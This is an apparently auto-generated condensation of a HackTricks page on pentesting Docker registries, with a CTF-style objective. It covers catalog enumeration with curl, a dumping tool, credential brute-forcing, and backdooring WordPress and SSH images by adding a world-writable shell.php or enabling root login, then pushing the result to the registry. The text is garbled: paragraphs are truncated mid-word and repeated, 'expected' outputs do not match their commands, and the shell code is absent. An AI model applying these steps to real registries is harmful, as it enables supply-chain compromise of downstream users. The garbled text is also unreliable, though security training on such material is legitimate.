# 5000 - Pentesting Docker Registry

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5FDE035B13F1A814`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/5000-pentesting-docker-registry.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/5000-pentesting-docker-registry.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

A storage and distribution system known as a Docker registry is in place for Docker images that are named and may come in multiple versions, distinguished by tags. These images are organized within Docker repositories in the registry, each repository storing various versions of a specific image. The functionality provided allows for images to be downloaded locally or uploaded to the registry, assuming the user has the necessary permissions. DockerHub serves as the default public registry for Docker, but users also have the option to operate an on-premise version of the open-source Docker registry/distribution or opt for the commercially supported Docker Trusted Registry. Additionally, variou

## Concept

A storage and distribution system known as a Docker registry is in place for Docker images that are named and may come in multiple versions, distinguished by tags. These images are organized within Docker repositories in the registry, each repository storing various versions of a specific image. The functionality provided allows for images to be downloaded locally or uploaded to the registry, assuming the user has the necessary permissions. DockerHub serves as the default public registry for Docker, but users also have the option to operate an on-premise version of the open-source Docker registry/distribution or opt for the commercially supported Docker Trusted Registry. Additionally, variou

## Objective

Reproduce the documented solution for 5000 - Pentesting Docker Registry and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Basic Information (command 2)
- HTTP/HTTPS
- Authentication

## Tools

nmap, curl, python, file, docker

## Phases

### analysis: Basic Information

A storage and distribution system known as a Docker registry is in place for Docker images that are named and may come in multiple versions, distinguished by tags. These images are organized within Docker repositories in the registry, each repository storing various versions of a specific image. The functionality provided allows for images to be downloaded locally or uploaded to the registry, assuming the user has the necessary permissions. DockerHub serves as the default public registry for Doc

```bash
docker pull my-registry:9000/foo/bar:2.1
```

**Expected:** PORT    STATE SERVICE  VERSION
5000/tcp open  http    Docker Registry (API: 2.0)

### analysis: Basic Information (command 2)

A storage and distribution system known as a Docker registry is in place for Docker images that are named and may come in multiple versions, distinguished by tags. These images are organized within Docker repositories in the registry, each repository storing various versions of a specific image. The functionality provided allows for images to be downloaded locally or uploaded to the registry, assuming the user has the necessary permissions. DockerHub serves as the default public registry for Doc

```bash
docker pull foo/bar
```

**Expected:** PORT    STATE SERVICE  VERSION
5000/tcp open  http    Docker Registry (API: 2.0)

### analysis: HTTP/HTTPS

Docker registry may be configured to use HTTP or HTTPS. So the first thing you may need to do is find which one is being configured:

```bash
curl -s http://{target_ip}:5000/v2/_catalog
#If HTTPS
Warning: Binary output can mess up your terminal. Use "--output -" to tell
Warning: curl to output it to your terminal anyway, or consider "--output
Warning: " to save to a file.

#If HTTP
{"repositories":["alpine","ubuntu"]}
```

### analysis: Authentication

Docker registry may also be configured to require authentication: If the Docker Registry is requiring authentication you can try to brute force it using this.\ If you find valid credentials you will need to use them to enumerate the registry, in curl you can use them like this:

```bash
curl -k https://{target_ip}:5000/v2/_catalog
#If Authentication required
{"errors":[{"code":"UNAUTHORIZED","message":"authentication required","detail":[{"Type":"registry","Class":"","Name":"catalog","Action":"*"}]}]}
#If no authentication required
{"repositories":["alpine","ubuntu"]}
```

### analysis: Authentication (command 2)

Docker registry may also be configured to require authentication: If the Docker Registry is requiring authentication you can try to brute force it using this.\ If you find valid credentials you will need to use them to enumerate the registry, in curl you can use them like this:

```bash
curl -k -u username:password https://{target_ip}:5000/v2/_catalog
```

### enumeration: Enumeration using DockerRegistryGrabber

DockerRegistryGrabber is a python tool to enumerate / dump docker degistry (without or with basic authentication)

**Expected:** usage: drg.py [-h] [-p port] [-U USERNAME] [-P PASSWORD] [-A header] [--list | --dump_all | --dump DOCKERNAME] url

     ____   ____    ____ 
    |  _ \ |  _ \  / ___|
    | | | || |_) || |  _ 
    | |_| ||  _ < | |_| |
    |____/ |_| \_\ \____|
     Docker Registry grabber tool v2 
     by @SyzikSecu

positional arguments:
  url                URL

options:
  -h, --help         show this help message and exit
  -p port            port to use (default : 5000)

Authentication:
  -U USERNAME        Username
  -P PASSWORD        Password
  -A header          Authorization bearer token

Actions:
  --list
  --dump_all
  --dump DOCKERNAME  DockerName

Example commands:
  python drg.py http://127.0.0.1 --list
  python drg.py http://127.0.0.1 --dump my-ubuntu
  python drg.py http://127.0.0.1 --dump_all
  python drg.py https://127.0.0.1 -U 'testuser' -P 'testpassword' --list
  python drg.py https://127.0.0.1 -U 'testuser' -P 'testpassword' --dump my-ubuntu
  python drg.py https://127.0.0.1 -U '

### enumeration: Enumeration using curl

Once you obtained access to the docker registry here are some commands you can use to enumerate it: {% hint style="warning" %} Note that when you download and decompress the blobs files and folders will appear in the current directory. If you download all the blobs and decompress them in the same folder they will overwrite values from the previously decompressed blobs, so be careful. It may be interesting to decompress each blob inside a different folder to inspect the exact content of each blob

**Expected:** #List repositories
curl -s http://{target_ip}:5000/v2/_catalog
{"repositories":["alpine","ubuntu"]}

#Get tags of a repository
curl -s http://{target_ip}:5000/v2/ubuntu/tags/list
{"name":"ubuntu","tags":["14.04","12.04","18.04","16.04"]}

#Get manifests
curl -s http://{target_ip}:5000/v2/ubuntu/manifests/latest
{
   "schemaVersion": 1,
   "name": "ubuntu",
   "tag": "latest",
   "architecture": "amd64",
   "fsLayers": [
      {
         "blobSum": "sha256:2a62ecb2a3e5bcdbac8b6edc58fae093a39381e05d08ca75ed27cae94125f935"
      },
      {
         "blobSum": "sha256:a3ed95caeb02ffe68cdd9fd84406680ae93d633cb16422d00e8a7c22955b46d4"
      },
      {
         "blobSum": "sha256:e7c96db7181be991f19a9fb6975cdbbd73c65f4a2681348e63a141a2192a5f10"
      }
   ],
   "history": [
      {
         "v1Compatibility": "{\"architecture\":\"amd64\",\"config\":{\"Hostname\":\"\",\"Domainname\":\"\",\"User\":\"\",\"AttachStdin\":false,\"AttachStdout\":false,\"AttachStderr\":false,\"Tty\":false,\"OpenStd

### analysis: Backdooring WordPress image

In the scenario where you have found a Docker Registry saving a wordpress image you can backdoor it.\ Create the backdoor: {% code title="shell.php" %} Create a Dockerfile: {% code title="Dockerfile" %} Create the new image, check it's created, and push it:

### analysis: Backdooring WordPress image (command 2)

In the scenario where you have found a Docker Registry saving a wordpress image you can backdoor it.\ Create the backdoor: {% code title="shell.php" %} Create a Dockerfile: {% code title="Dockerfile" %} Create the new image, check it's created, and push it:

```bash
FROM {target_ip}:5000/wordpress
COPY shell.php /app/
RUN chmod 777 /app/shell.php
```

### analysis: Backdooring WordPress image (command 3)

In the scenario where you have found a Docker Registry saving a wordpress image you can backdoor it.\ Create the backdoor: {% code title="shell.php" %} Create a Dockerfile: {% code title="Dockerfile" %} Create the new image, check it's created, and push it:

```bash
docker build -t {target_ip}:5000/wordpress .
 #Create
docker images
docker push registry:5000/wordpress #Push it
```

### analysis: Backdooring SSH server image

Suppose that you found a Docker Registry with a SSH image and you want to backdoor it.\ Download the image and run it: Extract the sshd_config file from the SSH image: And modify it to set: PermitRootLogin yes Create a Dockerfile like the following one: {% tabs %} {% tab title="Dockerfile" %} {% endtabs %} Create the new image, check it's created, and push it:

```bash
docker pull {target_ip}:5000/sshd-docker-cli
docker run -d {target_ip}:5000/sshd-docker-cli
```

### analysis: Backdooring SSH server image (command 2)

Suppose that you found a Docker Registry with a SSH image and you want to backdoor it.\ Download the image and run it: Extract the sshd_config file from the SSH image: And modify it to set: PermitRootLogin yes Create a Dockerfile like the following one: {% tabs %} {% tab title="Dockerfile" %} {% endtabs %} Create the new image, check it's created, and push it:

```bash
docker cp 4c989242c714:/etc/ssh/sshd_config .
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/5000-pentesting-docker-registry.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/5000-pentesting-docker-registry.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
